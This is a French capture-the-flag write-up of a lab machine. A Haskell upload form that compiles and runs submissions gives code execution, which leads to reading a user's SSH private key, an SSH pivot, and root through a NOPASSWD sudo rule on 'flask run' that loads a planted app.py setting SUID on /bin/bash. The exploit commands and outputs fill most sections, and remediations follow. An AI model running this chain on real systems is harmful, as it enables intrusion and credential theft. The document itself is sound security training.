# Fun With Functional #2

- **Catégorie :** Web / RCE / Élévation de privilèges
- **Difficulté :** non communiquée
- **Cible :** `10.10.0.70:5001` (hostname interne : `lambda`)
- **Objectif :** récupérer le `root.txt`
- **Flag :** `EPI{********}`

---

## Résumé de la chaîne d'exploitation

```
Formulaire d'upload Haskell (/homework) compile et EXÉCUTE le fichier envoyé
  └─> Upload de programmes Haskell "outils" faisant appel à `subprocess`/`readCreateProcess`
        ├─> whoami.hs   → confirme exécution en tant que www-data
        ├─> suid.hs     → liste des binaires SUID (rien d'exploitable direct)
        └─> privesc.hs  → users, process list, arborescence /var/www/html et /home/prof
              └─> readapp.hs → lecture du code source app.py (logique de compilation vulnérable)
                    └─> sshkey.hs → lecture de /home/prof/.ssh/id_rsa (clé privée SSH exposée)
                          └─> Connexion SSH avec la clé → shell `prof`
                                └─> sudo -l → (root) NOPASSWD: /usr/local/bin/flask run
                                      └─> Abus de l'auto-détection app.py par Flask CLI
                                            → exécution de code Python arbitraire en root
                                            → chmod u+s /bin/bash
                                                  └─> bash -p → shell root
                                                        └─> cat /root/root.txt  🏁
```

---

## Techniques utilisées

- RCE applicatif via un service qui compile et exécute sans sandboxing un code source fourni par l'utilisateur
- Détournement du langage "autorisé" (Haskell) pour appeler des commandes système arbitraires (`readCreateProcess`, lecture de fichiers)
- Énumération système à distance via des mini-programmes Haskell uploadés successivement
- Lecture de code source applicatif pour comprendre la logique métier et trouver d'autres fuites
- Exfiltration d'une clé privée SSH laissée accessible dans le home d'un utilisateur
- Pivot latéral via authentification SSH par clé
- Élévation de privilèges par abus d'une règle `sudo` NOPASSWD trop permissive (`flask run` sans arguments contraints)
- Détournement du chargement automatique d'application par Flask CLI (auto-détection de `app.py` dans le `cwd`) pour exécuter du code Python au moment de l'import, en root

## Outils utilisés

`curl`, `ghc` (compilateur Haskell, côté serveur), programmes Haskell "maison" (`whoami.hs`, `suid.hs`, `privesc.hs`, `readapp.hs`, `sshkey.hs`), `ssh`, `bash`, `sudo`, `flask`

---

## 1. Reconnaissance — analyse du service d'upload

Le service exposé en port `5001` propose un formulaire d'upload de programmes Haskell (`/homework`). Le fichier envoyé est automatiquement compilé avec `ghc` puis **exécuté** côté serveur, le résultat étant renvoyé dans `/uploads/<fichier>_results.txt`.

```bash
curl -s -F 'file=@whoami.hs' http://10.10.0.70:5001/homework && sleep 2 && \
curl -s http://10.10.0.70:5001/uploads/whoami.hs
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
sudo: a password is required
```

**Analyse :** le service exécute effectivement du code arbitraire côté serveur sous l'utilisateur `www-data`. Le concept pédagogique ("codez en Haskell, c'est sécurisé par nature") est un leurre — n'importe quel appel système (`subprocess`, `readCreateProcess`, `readFile`...) écrit en Haskell reste un appel système. Le premier essai avec un fichier `enum.hs` combinant plusieurs commandes (`id && sudo -n -l ... && find ...`) a échoué (exit 1), probablement à cause du chaînage `&&` en shell qui s'arrête à la première commande en échec (`sudo -n -l` sans mot de passe disponible) ; il a donc fallu découper les vérifications en programmes séparés.

---

## 2. Énumération système via des programmes Haskell dédiés

### 2.1 Binaires SUID

```bash
curl -s -F 'file=@suid.hs' http://10.10.0.70:5001/homework && sleep 2 && \
curl -s http://10.10.0.70:5001/uploads/suid.hs
```

```
/usr/bin/mount
/usr/bin/passwd
/usr/bin/umount
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/newgrp
/usr/bin/su
/usr/bin/chsh
/usr/bin/sudo
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
```

**Analyse :** liste de binaires SUID standard, aucun n'est directement exploitable pour une escalade (pas de version vulnérable connue, pas de binaire "exotique").

> Leçon : piste écartée, mais utile pour confirmer qu'il faut chercher ailleurs (fichiers de configuration, processus, code source de l'application).

### 2.2 Utilisateurs, processus et arborescence

```bash
curl -s -F 'file=@privesc.hs' http://10.10.0.70:5001/homework && sleep 3 && \
curl -s http://10.10.0.70:5001/uploads/privesc.hs
```

```
=== USERS ===
root:x:0:0:root:/root:/bin/bash
sync:x:4:65534:sync:/bin:/bin/sync
prof:x:1000:1000::/home/prof:/bin/bash

=== PROCESSES ===
root           1  bash /root/scripts/init.sh
root          16  sshd: /usr/sbin/sshd [listener]
root          17  sudo -u www-data python3 /var/www/html/app.py
www-data      19  python3 /var/www/html/app.py

=== FILES ===
/var/www/html/:
-rw-r--r-- 1 www-data www-data 3072 Jul 23 13:42 app.py
```

**Analyse :** un utilisateur `prof` existe avec un vrai shell et un `$HOME`. Le processus `python3 /var/www/html/app.py` est démarré **par root via `sudo -u www-data`**, ce qui explique pourquoi le service tourne en `www-data`. Le fichier `app.py` est lisible par `www-data` (propriétaire du fichier) : c'est une piste directe pour comprendre la logique du service et chercher d'autres failles.

---

## 3. Lecture du code source de l'application

```bash
curl -s -F 'file=@readapp.hs' http://10.10.0.70:5001/homework && sleep 2 && \
curl -s http://10.10.0.70:5001/uploads/readapp.hs
```

```
=== APP.PY ===
@app.route('/uploads/<filename>')
def uploaded_file(filename):
    for i in filename:
        if not i.isalpha() and i != ".":
            return "Couldn't compile your haskell program."
    results = open("/var/www/html/uploads/" + filename + "_results.txt","w")
    subprocess.run(["ghc","--make","/var/www/html/uploads/"+filename], ...)
    subprocess.run(["/var/www/html/uploads/"+filename.split(".")[0]], ...)
    return send_from_directory(...)

=== HOME PROF ===
drwxr-xr-x 1 prof prof 4096 Jul 23 13:42 .ssh
-rw-r--r-- 1 prof prof   37 Jul 23 13:42 user.txt
```

**Explication :** le code confirme que **tout** fichier `.hs` uploadé est compilé puis **exécuté sans aucune restriction** (pas de sandbox, pas de `seccomp`, pas de conteneur dédié), la seule "protection" étant un filtre cosmétique sur le nom de fichier (alphabétique + points). C'est la faille racine de tout le challenge : un simple upload devient une RCE complète en tant que `www-data`.

Le listing révèle aussi un dossier `.ssh` dans `/home/prof`, potentiellement lisible si les permissions sont trop larges — piste à creuser immédiatement.

---

## 4. Exfiltration de la clé privée SSH de `prof`

```bash
curl -s -F 'file=@sshkey.hs' http://10.10.0.70:5001/homework && sleep 2 && \
curl -s http://10.10.0.70:5001/uploads/sshkey.hs
```

```
=== SSH ===
-rw-r--r-- 1 prof prof  404 Jul 23 13:42 authorized_keys
-rw-r--r-- 1 prof prof 1679 Jul 23 13:42 id_rsa
-rw-r--r-- 1 prof prof  404 Jul 23 13:42 id_rsa.pub
-----BEGIN RSA PRIVATE KEY-----
[...clé RSA 2048 bits...]
-----END RSA PRIVATE KEY-----
```

**Analyse :** le fichier `id_rsa` de `prof` est lisible par `www-data` (permissions trop permissives / répertoire `.ssh` mal cloisonné), et le programme Haskell uploadé a pu le lire comme n'importe quel fichier grâce à la RCE. C'est une fuite critique : une clé privée SSH complète permet une authentification directe sans mot de passe.

**Identifiants / accès obtenus :** clé privée SSH de l'utilisateur `prof`.

---

## 5. Pivot — connexion SSH avec la clé volée

```bash
chmod 600 sshkey_id_rsa
ssh -i sshkey_id_rsa prof@10.10.0.70
```

```
prof@lambda:~$ id
uid=1000(prof) gid=1000(prof) groups=1000(prof)
```

**Analyse :** accès interactif obtenu en tant que `prof`, sans mot de passe, uniquement à partir de la fuite de fichier exploitée via la RCE Haskell.

---

## 6. Énumération des privilèges `sudo`

```bash
prof@lambda:~$ sudo -l
```

```
User prof may run the following commands on lambda:
    (root) NOPASSWD: /usr/local/bin/flask run
```

**Analyse :** `prof` peut exécuter `flask run` en root, sans mot de passe, et **sans argument imposé**. `sudo` ne restreint que le binaire appelé, pas son comportement interne. Or Flask CLI (via `python-dotenv`/`click`) résout automatiquement l'application à lancer en cherchant un fichier `app.py` (ou `wsgi.py`) dans le répertoire courant — répertoire que `sudo` préserve par défaut. C'est la faille d'escalade classique documentée sur GTFOBins pour `flask`.

---

## 7. Élévation de privilèges — abus de `flask run`

```bash
cd ~
cat > app.py << 'EOF'
import os
os.system("chmod u+s /bin/bash")
EOF

sudo /usr/local/bin/flask run
```

```
 * Tip: There are .env files present. Install python-dotenv to use them.
Error: Failed to find Flask application or factory in module 'app'. Use 'app:name' to specify one.
```

**Explication :** Flask affiche une erreur car aucune instance `Flask` n'est trouvée dans `app.py`, **mais le module a bien été importé avant cette vérification** — et c'est justement pendant cet import que le code Python arbitraire (`os.system(...)`) s'exécute, avec les privilèges de `sudo`, donc en **root**. L'échec apparent de la commande masque en réalité une exécution de code réussie.

```bash
prof@lambda:~$ ls -la /bin/bash
```

```
-rwsr-xr-x 1 root root 1298416 May  9 11:07 /bin/bash
```

**Analyse :** le bit SUID est bien positionné sur `/bin/bash` (`s` à la place du `x` du propriétaire), confirmant l'exécution en root.

```bash
prof@lambda:~$ /bin/bash -p
bash-5.2# id
```

```
uid=1000(prof) gid=1000(prof) euid=0(root) groups=1000(prof)
```

**Explication :** l'option `-p` (privileged) est indispensable : sans elle, bash détecte que `uid != euid` et abandonne automatiquement les privilèges élevés par sécurité.

**Identifiants / accès obtenus :** shell effectif root (`euid=0`).

---

## 8. Récupération du flag

```bash
bash-5.2# find / -name root.txt 2>/dev/null
bash-5.2# cat /root/root.txt
```

```
EPI{********}
```

🏁 **Challenge validé.**

---

## Remédiations (bonnes pratiques défensives)

- **Exécution non sandboxée de code utilisateur (RCE via `/homework`)** : ne jamais compiler/exécuter du code arbitraire soumis par un utilisateur non authentifié sur le serveur applicatif ; utiliser un environnement isolé et éphémère (conteneur jetable, sandbox `gVisor`/`firejail`, machine virtuelle dédiée sans accès réseau ni filesystem sensible), avec quotas CPU/mémoire/temps stricts.
- **Filtrage de nom de fichier insuffisant comme unique protection** : la validation du nom (`isalpha`) ne protège en rien contre l'exécution du contenu du fichier ; la sécurité doit porter sur l'exécution elle-même, pas sur le nommage.
- **Permissions trop permissives sur `/home/prof/.ssh/id_rsa`** : restreindre les clés privées SSH en `600`, appartenant strictement à leur propriétaire, et s'assurer qu'aucun processus tiers (ici `www-data` via la RCE) ne peut y accéder.
- **Règle `sudo` NOPASSWD trop permissive sur `flask run`** : éviter d'accorder du `sudo` sans mot de passe sur des interpréteurs ou CLI capables de charger du code arbitraire (Flask, Python, etc.) ; si nécessaire, fixer explicitement `FLASK_APP` via une variable d'environnement contrôlée côté sudoers (`env_keep`) plutôt que de laisser l'auto-détection basée sur le `cwd`, ou utiliser un wrapper qui force le module et le `cwd` de manière non modifiable par l'utilisateur.
- **Service Flask lancé par root via `sudo -u www-data`** : limiter les privilèges du processus parent au strict nécessaire, et isoler le compte de service (`www-data`) sans accès en lecture aux répertoires personnels des autres utilisateurs.